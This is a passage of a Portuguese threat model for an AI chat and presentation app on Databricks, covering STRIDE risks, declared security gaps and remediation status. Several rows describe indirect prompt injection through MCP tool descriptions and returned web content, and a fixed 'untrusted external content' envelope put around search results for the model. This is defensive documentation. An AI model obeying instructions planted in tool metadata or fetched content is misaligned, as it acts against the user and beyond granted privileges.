| **S**poofing | Admin por grupo do workspace depende de SCIM com token do usuário. | `userGroups` com TTL de 5 min | Baixo: falha de SCIM nega grupo, não concede. | Nenhuma imediata. |
| **T**ampering | Modelo ou conteúdo de terceiros injeta HTML/JS em slide ou documento. | C6, C7, C8 | Baixo para execução (sandbox); o HTML do slide preserva CSS e estrutura do modelo. | Manter a sanitização; testar regressões em `scripts/deck-html-qa.mjs`. |
| **T**ampering | Usuário altera artefato de outro usuário pelo `PATCH /api/decks/:id` etc. | Ownership checado nas rotas de artefato | Baixo (G2 e G13 fechadas): a escrita também é limitada por RLS com `FORCE` sob a identidade do chamador (`withTx`), e `server/isolation.test.js` prova, como o papel não-dono do app, que um `SELECT` cru em cada tabela por usuário devolve 0 linhas alheias. No caminho do SP, um `WHERE` errado já não expõe a linha de outro usuário; o fallback por usuário recusa um papel `BYPASSRLS` ou superusuário (G15). | Manter a suíte de isolamento na CI; rodá-la contra uma branch Lakebase real (G-live-7). |
| **R**epudiation | Um admin nega uma ação administrativa (criar admin, alterar catálogo MCP, política de ferramentas, templates, modelos, configurações), ou alguém apaga o rastro dela. A trilha também guarda linhas `ephemeral.started` só de contagem (chats temporários, migração 0011): elas registram que um chat temporário começou, nunca de quem nem sobre o quê. | Tabela `admin_audit` só de inserção, gravada na própria transação da mutação; hash do ator com chave; a concessão do primeiro admin do deploy também é auditada (G8, fechada) | Baixo: um admin com acesso de dono do banco fora do app ainda pode alterar a tabela; sem `APP_AUDIT_HASH_KEY` os hashes são os legados sem sal (um aviso no boot); linhas gravadas antes de 2026-11-19 mantêm o hash legado. | Configurar `APP_AUDIT_HASH_KEY` (`bundle/optional/audit-hash-key-secret.yml.example`); manter `system.access.audit` para os eventos da plataforma. |
| **I**nformation disclosure | Um bug de query lê conversas de outro usuário. | C2, C3, RLS com `FORCE` nas tabelas do app, no caminho do SP (G2, migração 0003; exceções na TB4), suítes de isolamento (G13) | Baixo no caminho do SP: o banco filtra pela identidade da transação mesmo que falte um `WHERE`. O fallback por usuário recusa um papel `BYPASSRLS` ou superusuário, então nenhuma requisição roda fora das políticas (G15). Os caminhos que restam são código que roda sem `withTx` (um teste de lint proíbe `withClient(` fora de `server/db/pool.ts`) e a janela transitória de passagem do deploy ([§3, TB9](#3-fronteiras-de-confiança)). | Manter o teste de lint e a suíte de isolamento; fechar a passagem em `migrate.mjs grants` a cada deploy. |
| **I**nformation disclosure | Um membro removido de um projeto (ou um admin do app, ou um grupo cuja checagem SCIM falhou) continua lendo as conversas do projeto. | C19, TB9: política restritiva em `chat_sessions`, grupos falham fechado, admin sem acesso implícito | Baixo: provado no banco (`server/isolation.projects.test.js`). Resta o cache de grupos: quem sai de um grupo no workspace mantém o acesso por até 5 min. | Nenhuma imediata; reduzir `GROUPS_TTL_MS` se 5 min for longo demais. |
| **I**nformation disclosure | A CA do servidor Lakebase não é verificada na conexão. | TLS ligado por padrão (`PGSSLMODE=require`; `disable` serve só para um banco local); verificação opcional C21 | Médio por padrão (G3, aberta): sem `PG_SSL_CA` nem `PG_SSL_VERIFY=1`, `pgSslOptions` devolve `rejectUnauthorized: false`; um atacante no caminho de rede do workspace poderia se passar pelo servidor. | Definir `PG_SSL_CA` (ou `PG_SSL_VERIFY=1`) no ambiente quando a cadeia for confirmada (G-live-6); depois tornar a verificação o padrão. |
| **I**nformation disclosure | Dados do usuário saem para terceiros via MCP/A2A que ele configurou. | Conexões são por usuário | Depende do destino configurado pelo usuário; o app não filtra conteúdo enviado. | Documentar; permitir allowlist de destinos por admin. |
| **I**nformation disclosure | Logs gravam mensagens de erro de banco/gateway que podem conter fragmentos de dados. | C20 | Baixo (G11, mitigada): a redação é por padrões (e-mails, tokens, SQL), então um fragmento de texto livre que não case com nenhum padrão ainda poderia aparecer em `msg`. | Manter o acesso aos logs restrito; ampliar os padrões quando um novo vazamento for achado. |
| **D**enial of service | Um usuário dispara muitos turnos e consome o orçamento de tokens do workspace. | C17 (12 turnos/min, 120 req/min por usuário); ledger por usuário; limites do workspace | Médio (G4): o limite é por processo e não é uma cota de custo; um usuário ainda gasta até 12 turnos/min. | Orçamentos nativos do Unity AI Gateway por usuário ou grupo para o teto de custo. |
| **D**enial of service | Muitas conexões concorrentes esgotam o pool. | Um pool compartilhado do SP com `max: 8` por processo (`POOL_OPTS`, `server/db/pool.ts`; não existe `PG_POOL_MAX`) | Baixo: com 50 usuários virtuais o pool manteve 8 conexões com no máximo 2 ativas e latência de leitura estável (`docs/performance.md` §3). Acima disso, as consultas esperam por uma conexão. | Medir de novo com `npm run loadtest` antes de subir o teto. |
| **D**enial of service | Upload grande ou SSE longo prendem o processo. | Limites de tamanho por rota (C11), rate limit (C17) | Baixo a médio. | Medir; ajustar timeouts. |
| **E**levation of privilege | Ferramenta ou MCP leva o modelo a agir além do que o usuário pode. | Ferramentas com OBO (C10) | Médio: não há política de confirmação para ações de escrita em ferramentas externas. | Limitar ferramentas de escrita por política (`app_tool_policy`); confirmação humana. |
| **E**levation of privilege | Descrição de tool MCP com instrução maliciosa altera o comportamento do modelo (prompt injection indireta). | `server/domains/chat/toolMetadata.ts` neutraliza descrições, instruções e schemas de MCP, títulos de sala Genie e comentários de função UC antes do prompt (G7, mitigada) | Médio: a sanitização reduz o risco e não o remove; o conteúdo que uma tool *devolve* continua sendo dado que o modelo lê (G12). | Manter os metadados de tool atrás de `toolMetadata.js`; restringir ferramentas de escrita por política. Uma chamada, emitida pelo modelo, a uma tool MCP externa de escrita também espera a aprovação do usuário no servidor (C-06, veja a seção seguinte). |
| **E**levation of privilege | Requisição de escrita cross-site (CSRF) em rotas `POST/PUT/PATCH/DELETE`. | `server/csrfGuard.ts` (`Sec-Fetch-Site: cross-site` → 403 sempre; senão `Origin`/`Referer` ≠ host → 403), antes do rate limit e, no boot legado, antes do parse do corpo | Baixo (G5): navegadores antigos sem `Sec-Fetch-Site` nem `Origin` não são cobertos. No boot AppKit o corpo já foi lido e parseado (até 64 MB) quando a recusa acontece (C11). | Confirmar `SameSite` do cookie do proxy (G-live, §7.1). |

### 6.1 Correlacionando a trilha de auditoria com os logs

Os dois registros identificam uma pessoa por um hash do e-mail em minúsculas, mas deixam de ser o mesmo valor quando a chave de auditoria é configurada:

| Onde | Valor | Precisa do segredo? |
|---|---|---|
| Logs de requisição, `user_hash` | 12 primeiros hex de `sha256(e-mail)` (`userHash`, `server/log.ts`) | Não |
| `admin_audit.actor_hash` (e um `target` usuário) com `APP_AUDIT_HASH_KEY` definida | `h2:` + 12 primeiros hex de `HMAC-SHA256(APP_AUDIT_HASH_KEY, e-mail)` (`auditHash`, `server/audit.ts`) | Sim |
| `admin_audit.actor_hash` sem a chave, ou uma linha gravada antes de 2026-11-19 | igual a `user_hash` (sem o prefixo `h2:`) | Não |

Portanto, **com a chave definida, uma linha de auditoria não se junta às linhas de log pelo hash, e isso é intencional**: o objetivo da chave é que quem lê a tabela de auditoria (ou um backup do banco) não consiga confirmar um e-mail chutado sem o segredo do app, enquanto o hash dos logs não tem chave e pode ser conferido contra uma lista de e-mails por qualquer um que leia os logs. A linha de auditoria não tem `request_id`.

Um operador que tem o segredo e *já sabe* qual pessoa procurar pode calcular os dois valores e buscar em cada fonte (o segredo fica no shell; nunca é impresso):

```bash
APP_AUDIT_HASH_KEY=<the secret> node -e "
const c = require('node:crypto');
const e = process.argv[1].trim().toLowerCase();
console.log('admin_audit.actor_hash', 'h2:' + c.createHmac('sha256', process.env.APP_AUDIT_HASH_KEY).update(e).digest('hex').slice(0, 12));
console.log('logs user_hash        ', c.createHash('sha256').update(e).digest('hex').slice(0, 12));
" person@example.com
```

Para ligar uma linha de auditoria à requisição que a causou, use o timestamp `at` da linha e a rota de admin (`action`, `target`) contra as linhas de log daquele minuto (`route`, `status`), e o `user_hash` da segunda linha acima. Se você rotacionar a chave, as linhas com hash da chave anterior deixam de casar com um novo hash do mesmo e-mail; mantenha a mesma chave entre deploys. Runbook: [operations.md §6.8](operations.md#68-retenção-instruções-da-organização-e-trilha-de-auditoria-de-admin).

---

## 7. Lacunas declaradas

Lacunas são ausências verificadas no código, não suposições. A severidade considera
impacto e probabilidade no estado atual. A coluna *Evidência* é o achado original; a coluna
*Status* é o estado atual, com evidência de `arquivo:função` e de PR (os números de linha
mudam, então o nome da função é a âncora durável). Legenda do status: **Fechada** (o controle
existe e um teste o prova), **Mitigada** (o risco foi reduzido; o residual está declarado),
**Aceita** (conhecida, deliberada), **Aberta** (ainda sem controle; dono e próximo passo na
[§7.3](#73-lacunas-abertas-dono-e-próximo-passo)).

| ID | Lacuna | Evidência (achado original) | Severidade | Status |
|---|---|---|---|---|
| **G1** | Fallback de identidade quando `x-forwarded-email` está ausente | `userEmail()` em `server/index.js` cai em `DATABRICKS_USER_EMAIL` e depois `ana.silva@example.com` | Média (defesa em profundidade) | **Fechada** em `server/requestIdentity.ts` (a chave `LOCAL_DEV_IDENTITY`/`LOCAL_DEV_MODE`; teste `server/requestIdentity.test.ts`): no runtime de Apps, sem `x-forwarded-email` a resposta é 401; a identidade de ambiente só vale com `LOCAL_DEV_MODE=1`/`LOCAL_DEV_IDENTITY=1` e sem `DATABRICKS_APP_*`. |
| **G2** | Isolamento só pelo `WHERE`; SP com DML em todo o schema `public`; sem RLS nem suíte de isolamento | — | **Alta** | **Fechada (W1-5 + W2-1).** Schema `ai_prism` com dono neutro e grants mínimos (0002); RLS `ENABLE` + `FORCE` nas 20 tabelas do app (0003): 14 por usuário (`user_email` direto ou via `chat_sessions`/`chat_messages`; desde a migração 0010, o ledger entre elas também tem a leitura de admin só de SELECT `aipa_admin_read`), 2 mistas (próprias ou globais; global só com a flag de admin), 4 de admin (leitura livre, escrita só com a flag). O SP não é dono e não tem `BYPASSRLS` (`server/rls.test.js` confere `rolbypassrls = false` e dono ≠ `current_user`); toda query passa por `withTx` (teste de lint: nenhum `withClient(` fora de `pool.js`). O backfill entre usuários do ledger virou migração de dados do dono (`migrate.mjs backfill-usage`). PRs #77, #81. Falta a prova numa branch Lakebase real (G-live-7). |
| **G3** | `rejectUnauthorized: false` na conexão com o Lakebase | `connInfo` em `server/db.ts` (agora `pgSslOptions` em `server/db/pool.ts`) | Média | **Aberta por padrão; existe um controle opt-in (W1-5, PR #77).** `pgSslOptions` em `server/db/pool.ts` verifica o certificado do servidor quando `PG_SSL_CA` está definida (ancora a CA) ou `PG_SSL_VERIFY=1` (repositório de confiança do Node); sem nenhuma das duas a conexão é criptografada, mas não verificada (`rejectUnauthorized: false`). Testes: `server/pgSsl.test.ts`. Documentado no `SECURITY.md` ("TLS for Postgres"). Deixada aberta porque ligá-la para todos exige a cadeia do Lakebase confirmada num deploy real (G-live-6). |
| **G4** | Sem rate limit nem cota por usuário no app | Antes: nenhum middleware de limite | Média (era Alta para custo) | **Mitigada** em `server/middleware/rateLimit.ts` (C17): token bucket por usuário, 120 req/min e 12 turnos/min, 429 + `Retry-After`, ajustável por env (PR #76; testes em `server/middleware/rateLimit.test.ts` e `server/httpHardening.test.js`). Continua aberto: o limite é por processo (várias instâncias multiplicam o teto) e não é uma cota de custo; o teto de gasto fica com os orçamentos do Unity AI Gateway. |
| **G5** | Sem token anti-CSRF próprio | Rotas de escrita aceitam JSON/multipart sem token | Baixa (era Média) | **Mitigada** (PR #76) em `server/csrfGuard.ts`: escrita (`POST/PUT/PATCH/DELETE`) em `/api/*` com `Sec-Fetch-Site: cross-site` recebe 403 mesmo que o `Origin` pareça do app; sem `Sec-Fetch-Site`, `Origin`/`Referer` de outro host recebe 403 (testes em `server/csrfGuard.test.ts` e `server/httpHardening.test.js`, variantes de `Sec-Fetch-Site` e `Origin`). A recusa vem antes do rate limit e, no boot legado, antes de ler o corpo; no boot AppKit o `express.json` do AppKit já leu e parseou o corpo (até 64 MB) antes do guard, então uma escrita cross-site ainda é recusada, mas custa a leitura (C11). Pendente G-live: `SameSite` do cookie do proxy (§7.1). |
| **G6** | Sem cabeçalhos de segurança do próprio app (CSP, HSTS etc.) | Antes: nenhum `setHeader` de segurança global | Baixa | **Mitigada em parte** (PR #76): `server/securityHeaders.ts` aplica `nosniff`, `Referrer-Policy: same-origin`, `X-Frame-Options: SAMEORIGIN` e uma CSP aplicada conservadora (`frame-ancestors 'self'; base-uri 'self'; object-src 'none'; form-action 'self'`), sem `X-Powered-By`; `server/middleware/security.ts` soma `Permissions-Policy: microphone=(self), camera=()` e a CSP alvo em **report-only** com coleta em `/api/csp-report` (C18). Desde a 2.0.0 (md-exfil, ADR-9) a CSP aplicada também traz as diretivas de egress e `default-src 'self'; script-src 'self' 'unsafe-inline'`: um script remoto carregado por um card do design system ou por um slide que passou pelo sanitizador é bloqueado e reportado (`CSP_EGRESS=report` reverte as duas). `script-src` nunca aceita uma origem permitida, `blob:`, `'unsafe-eval'` ou `*`, então um design system que precise de uma biblioteca a embute no zip. Residual: enquanto script inline roda num frame com sandbox, o WebRTC continua aberto (uma sonda no Chromium enviou um pacote STUN do frame a um listener de loopback); a navegação do frame para um host externo é bloqueada pelo `frame-src` aplicado (mesma sonda: nenhuma requisição chegou). Fechar o WebRTC exige esses iframes em origem e política próprias. HSTS fica com o proxy. `Referrer-Policy` fica em `same-origin` (mais estrita que `strict-origin-when-cross-origin`: não envia nem a origem a sites externos). |
| **G7** | Metadados de MCP/A2A/Genie/UC não são sanitizados antes do prompt | Achado original: só truncamento em `externalMcp.js`; `sanitize` em `tools.js` tratava nomes de tool, não descrições | Média a alta | **Mitigada**: `sanitizeMetadata`, `sanitizeLabel` e `quoteMetadata` em `server/domains/chat/toolMetadata.ts` neutralizam descrições, instruções e schemas de MCP, títulos de sala Genie e comentários de função UC antes do prompt. Conteúdo retornado por tools (web, MCP) continua tratado como dado, ver G12. |
| **G8** | Sem trilha de auditoria própria para ações administrativas | Antes: nenhuma tabela de auditoria no DDL de `server/db.ts` | Média | **Fechada (W2-5 + W2-17).** `server/migrations/0007_settings_audit.up.sql:46` (tabela `admin_audit`), `:103-106` (RLS: só admins leem; inserir exige o flag de admin, a varredura só linhas `'system'`/`retention.*`; desde a migração 0011 (W3-6), qualquer identidade também pode inserir uma linha `ephemeral.started` só de contagem por `aipe_started_insert`, com ator `system`, sem alvo e com detalhes vazios, de modo que não carrega sessão, usuário nem conteúdo; sem política de UPDATE/DELETE), `:122` (`FORCE`); `server/db/grants.ts:228` (revoga UPDATE/DELETE/TRUNCATE); `server/audit.ts:104` (`recordAdminAction`, na transação da mutação) e `:195` (`ADMIN_MUTATION_ROUTES`, toda rota admin classificada); `server/db/admin.ts:92` (`listAdminAudit`, `GET /api/admin/audit`, só admins); hash do ator com chave `server/audit.ts:43` (`auditHash`) e aviso único no boot `:52-61`; semente do primeiro admin `server/audit.ts:137` (`recordBootstrapAdminSeeds`), chamada pelo `ensureSchema` logo depois das migrações (`server/db.ts:89`); a semente do lado do deploy é o `INSERT INTO app_admins … 'auto-config'` em `bundle/auto_config.py` (em torno de `:568`). Toda mutação admin grava uma linha na própria transação (nenhuma linha sem a mudança, nenhuma mudança sem a linha); o papel do app não altera nem apaga uma linha, quaisquer que sejam os flags. O ator (e um alvo usuário) é `h2:` + os 12 primeiros hex de HMAC-SHA256(`APP_AUDIT_HASH_KEY`, e-mail em minúsculas), então a trilha não se reverte com um dicionário de e-mails sem o segredo do app. **O esquema do hash mudou em 2026-11-19:** linhas sem o prefixo `h2:` são o sha256 legado sem sal (o mesmo valor de `user_hash` nos logs) e ficam como estão (sem nova chave); sem a chave o app continua gravando o esquema legado e registra um aviso no boot. A semente do primeiro admin do deploy (`added_by = 'auto-config'`) roda antes de a migração 0007 existir, então o app grava a linha `admins.add` dela (ator `auto-config`, alvo com hash, host do workspace, sem e-mail) logo depois das migrações, uma vez por concessão. Testes: `server/settingsAudit.test.js`, `server/auditHash.test.ts`. PRs #84, #97. Como correlacionar uma linha de auditoria com os logs: [§6.1](#61-correlacionando-a-trilha-de-auditoria-com-os-logs). |
| **G9** | Sem varredura de dependências no CI (`audit=false` no `.npmrc`); o bundle embute as dependências | `.npmrc`, `.github/workflows/ci.yml` | Média | **Aberta (existe uma varredura só de relatório).** A CI roda `npm audit --omit=dev` e `npm audit` na etapa `npm audit (report-only)` de `.github/workflows/ci.yml` com `continue-on-error: true`, então os achados aparecem no log do job, mas nunca falham um PR; o `.npmrc` mantém `audit=false` para a instalação no deploy. O bundle embute as dependências, então uma correção só chega ao deploy depois que o bundle é reconstruído. Dono e próximo passo: [§7.3](#73-lacunas-abertas-dono-e-próximo-passo). |
| **G10** | Imagens são lidas com o token do SP, não com o do usuário | `server/imageStore.ts` | Baixa (depende de G2 para a checagem de dono) | **Aceita.** Os bytes são lidos com o token do SP (`storageToken` em `server/imageStore.ts`) só depois da checagem de dono na linha de `chat_images`, que agora o RLS aplica no banco (G2 fechada); o token do próprio usuário não mudaria o que ele alcança. |
| **G11** | Logs sem redação; mensagens de erro podem ter trechos de dados | Achado original: `console.warn(...e.message)` em `server/db.ts` e `server/index.js` | Baixa | **Mitigada (W1-3, PR #78).** Todo log do servidor passa por `server/log.ts`: oito chaves fixas, outros campos descartados, `redact()` em `msg` (e-mails, tokens, SQL), `email` → `user_hash`; `server/log.test.ts` quebra o build se `console.*` voltar a `server/`. Residual: a redação é por padrões, então um fragmento de texto livre que não case com nenhum padrão ainda pode chegar a `msg`; a retenção dos logs fica com a plataforma. |
| **G12** | Conteúdo de terceiros (web, anexos) entra no contexto sem marcação de não confiável | Anexos entram como bloco de texto no turno | Média | **Mitigada para `web_search`** (W2-11a): todo resultado de busca, de qualquer backend, sai de um único renderizador (`renderWebSearchForModel` em `server/domains/web/webSearch/index.ts`) dentro do envelope fixo `[CONTEÚDO EXTERNO DA WEB — não confiável; …]` … `[FIM DO CONTEÚDO EXTERNO]`, com os marcadores neutralizados dentro do conteúdo e limites de itens e tamanho (teste por adapter em `server/domains/web/webSearch/webSearch.test.ts`). PR #88. Continua aberta para anexos e para o texto de `web_fetch`: o `web_fetch` devolve o texto da página por `server/domains/web/web.ts` sem o envelope. |
| **G13** | Nenhum teste automatizado de isolamento entre usuários na CI | `package.json` e `.github/workflows/ci.yml` | Alta (habilita G2) | **Fechada no banco**: `server/isolation.test.js` (19 casos) roda `db.js` como o papel não-dono `ai_prism_app` (`scripts/ci/pg-roles.sql`) sob RLS, incluindo um `SELECT` cru em cada tabela por usuário (0 linhas alheias); `server/rls.test.js` (16 casos) cobre políticas, `FORCE`, atributos do papel, uso de índices e o round trip da 0003. CI: `--fail-on-skip --expect server/isolation.test.js=19 --expect server/rls.test.js=16`. PRs #77, #81. Falta rodar contra uma branch Lakebase efêmera (G-live-7). |
| **G14** | Busca na web: a consulta sai do workspace para o provedor de busca; o serviço MCP de busca designado usa credencial compartilhada | `server/domains/web/webSearch/` (W2-11a, ADR 0007) | Média | **Mitigada, risco residual aceito.** A descrição da tool proíbe dados internos, nomes de clientes e conteúdo de anexos na consulta; uma política de Sensitive Data Detection do gateway (Beta) pode ser anexada ao MCP Service. Logs: uma linha por tentativa sem consulta, resultado nem texto de erro do provedor (teste em `webSearch.test.js`). O serviço designado em `WEB_SEARCH_MCP_SERVICE` é a **única exceção** à recusa de credencial compartilhada (PR #83), limitada por seis invariantes testados: uma só tool fixa é chamada (nunca "a primeira" da lista); os argumentos são montados pelo app só com consulta e limite; descrições, instruções e schema do servidor nunca chegam ao prompt; `admitMcpConnection` fica intacto e continua recusando o serviço em todo caminho do usuário; com a tool nativa ativa, refs do usuário a `system.ai.web_search` ou ao serviço designado são ignoradas no turno; a documentação exige seleção de tools no serviço. As duas chamadas MCP usam o token do usuário (grants, rate limit e auditoria do gateway por usuário); a chave do provedor fica na connection do UC, nunca no app. Chave de fallback (Brave/Tavily): secret do Apps, lida pelo SP, nunca logada nem exibida (o status de admin só mostra presença). Lacuna conhecida até a W2-11d: com a tool nativa desligada, uma ref antiga a esse serviço ainda chega ao modelo. |
| **G15** | O fallback do Lakebase para o papel do próprio chamador (`createWithClient`, `server/db/pool.ts`) podia executar um chamador cujo papel tem `BYPASSRLS` ou é superusuário (a identidade que faz o deploy, `docs/performance.md` §2.1) fora das políticas enquanto o SP está indisponível | — | **Média** | **Mitigada.** `assertFallbackRlsBound` (`server/db/pool.ts:343`, chamada por `createWithClient` em `server/db/pool.ts:385`) lê `rolsuper` e `rolbypassrls` de `current_user` logo após conectar, uma vez por conexão, e recusa a requisição com 503 (`lakebase_fallback_refused`) antes de qualquer trabalho; testes em `server/spFallback.test.js`. Vale com credenciais do SP configuradas ou no Databricks Apps; o desenvolvimento local não é checado; nenhuma configuração a desliga. A leitura de contexto de projeto de um turno (N1a, `server/projectContext.ts`) é mais um chamador: a guarda roda antes da transação e do orçamento de `statement_timeout` dela, e uma recusa ali é registrada e o turno fica sem contexto de projeto, nunca com uma leitura fora das políticas. Residual: durante uma indisponibilidade do SP a identidade que faz o deploy não consegue usar o app (disponibilidade trocada por isolamento, decisão D11). Responsável: responsável técnico. |

### 7.1 Pendências de verificação no ambiente real (G-live)

Itens que só um deploy real responde. Nenhum foi verificado ainda ("Não verificado"); cada um decide um
ajuste nos controles acima.

| Item | O que verificar | Decide | Status |
|---|---|---|---|
| G-live-1 | Atributo `SameSite` do cookie de sessão do Apps proxy | Se `Lax`/`Strict`, o navegador já não envia o cookie em `POST` cross-site, e o guard de CSRF vira defesa em profundidade (G5) | Não verificado |
| G-live-2 | Quais destes cabeçalhos o proxy já define ou sobrescreve: `Content-Security-Policy(-Report-Only)`, `X-Frame-Options`, `Referrer-Policy`, `Permissions-Policy`, `Strict-Transport-Security` | Evita cabeçalhos duplicados ou conflitantes (G6) | Não verificado |
| G-live-3 | Se a UI do Apps (ou outro produto do workspace) exibe o app num iframe: violações `frame-ancestors` em `/api/csp-report` | Valor de `frame-ancestors` quando a CSP passar a ser aplicada (`'none'` ou a origem do workspace) | Não verificado |
| G-live-4 | Volume e tipo das violações em `/api/csp-report` num uso real (deck editor, preview de design system, fontes do DS) | Política aplicada final (G6) | Não verificado |
| G-live-5 | Número de instâncias do app em produção | Se o rate limit em memória (G4) precisa de estado compartilhado | Não verificado |
| G-live-6 | Se a cadeia de certificados do servidor Lakebase valida contra o repositório de confiança do Node no runtime do Apps (`PG_SSL_VERIFY=1`), ou qual CA ancorar em `PG_SSL_CA` | Se a verificação (G3) pode virar o padrão | Não verificado |
| G-live-7 | As suítes de isolamento (`server/isolation.test.js`, `server/rls.test.js`) e `npm run loadtest` contra uma branch Lakebase real, não só o Postgres descartável da CI | Confirma G2/G13 no motor de produção | Não verificado |
| MCP Apps pelo gateway e pelo proxy do Apps | Se o Unity AI Gateway repassa a capacidade `extensions`, o `_meta` das tools e o `resources/read` de um servidor MCP App, e se o navegador recebe a CSP e o `X-Frame-Options` da View sem alteração pelo proxy do Apps | Se o MCP Apps pode ser ligado; se o proxy reescrever os cabeçalhos, a View passa para uma origem de sandbox dedicada (ADR-0019) | Verificado em 2026-11-23: o gateway repassa os três, e o proxy do Apps devolveu a CSP e o `X-Frame-Options` da View idênticos, byte a byte, aos do próprio app; não é preciso uma origem de sandbox dedicada ([operations.md §6.16](operations.md#616-mcp-apps-o-que-a-verificação-ao-vivo-mostrou)) |

### 7.2 Acompanhamentos (decisões de produto, não implementados)

| Item | O que fazer | Por que | Dono | Status |
|---|---|---|---|---|
| F-1 | Apertar os orçamentos do cliente na edição por IA do deck: um teto para as notas do apresentador (hoje sem limite no editor e no servidor) e um orçamento que some anexos **e** o deck enviado, menor que o atual (34M caracteres de anexos) | O pior caso admitido hoje (4 imagens de 6 MiB + nota de 9 MiB ≈ 45,4 MB) obrigou a classe `studioMedia` a 48 MiB e o parser do AppKit a 64 MB para todas as rotas; uma nota maior que ~11 MiB ainda recebe 413. Orçamentos menores deixam baixar os dois limites | Produto (dono do estúdio de deck) | Feito (W2-16): 9 MiB por nota, 4 anexos de 6 MiB, aplicados pelo servidor e conferidos pelo editor; `studioMedia` derivado deles (46 MiB). O parser do AppKit fica em 64 MB por decisão |

### 7.3 Lacunas abertas: dono e próximo passo

| ID | Dono | Próximo passo | Pronta quando |
|---|---|---|---|
| G3 | Operador/quem faz o deploy (define a variável); mantenedores (mudam o padrão) | Rodar G-live-6 num workspace real; definir `PG_SSL_CA` (ou `PG_SSL_VERIFY=1`) no `app.yaml`; se funcionar, tornar a verificação o padrão em `pgSslOptions` | Um app implantado conecta com a verificação ligada e o smoke test passa |
| G9 | Mantenedores | Transformar a etapa `npm audit` só de relatório em uma barreira para achados `high` quando a linha de base estiver limpa, e adicionar um PR automático de atualização de dependências; reconstruir e liberar o bundle após cada correção | Um aviso `high` na árvore completa falha o PR |
| G15 | Responsável técnico | Manter as credenciais do SP saudáveis (alerta A3): durante uma indisponibilidade do SP, um fallback sob um papel `BYPASSRLS` ou superusuário é recusado | Uma requisição de fallback sob esse papel devolve 503, e um teste prova isso |

A G11 está mitigada, não aberta: veja a sua linha.

---

## 8. Premissas sobre a plataforma

O app assume que a plataforma faz o que está descrito abaixo. Se alguma premissa
falhar, o modelo deste documento muda.

- O **Apps proxy** autentica o usuário e é o único caminho até o processo, e reescreve
  `x-forwarded-email` e `x-forwarded-access-token` a partir da sessão autenticada.
- O **token OBO** entregue ao app tem somente os escopos declarados em
  `user_api_scopes` (o bundle, não `app.yaml`, é quem os aplica no deploy).
- O **Lakebase** é acessível só pela rede do workspace e autentica o SP e o usuário
  pelo token de conexão emitido pela plataforma.
- O **UC Volume** e o catálogo `ai_prism` são criados pelo job de auto-config com
  `READ/WRITE VOLUME` concedido apenas ao SP do app.
- Criptografia em repouso e em trânsito do workspace segue a configuração da própria
  plataforma (incluindo chaves gerenciadas pelo cliente, quando configuradas).
- A auditoria da plataforma (`system.access.audit`) registra os eventos de workspace e de
  Unity Catalog. A `admin_audit` do próprio app cobre as ações administrativas do app (G8,
  fechada) e não substitui a trilha da plataforma.

---

## 9. Como manter este documento

- Revisar a cada mudança em `server/authz.ts`, `server/db/pool.ts` (`withTx`,
  `pgSslOptions`, `POOL_OPTS`), `server/db/grants.ts`, `server/migrations/`,
  `server/log.ts`, `server/audit.ts`, `databricks.yml` (`user_api_scopes`, recursos) e em
  qualquer rota nova sob `/api/`.
- Ao fechar uma lacuna, mover a linha para a tabela de controles e citar o teste que a
  cobre.
- Mudanças que alteram uma fronteira de confiança (novo recurso acessado com o SP, nova
  fonte de conteúdo de terceiros) exigem atualizar a [§3](#3-fronteiras-de-confiança).
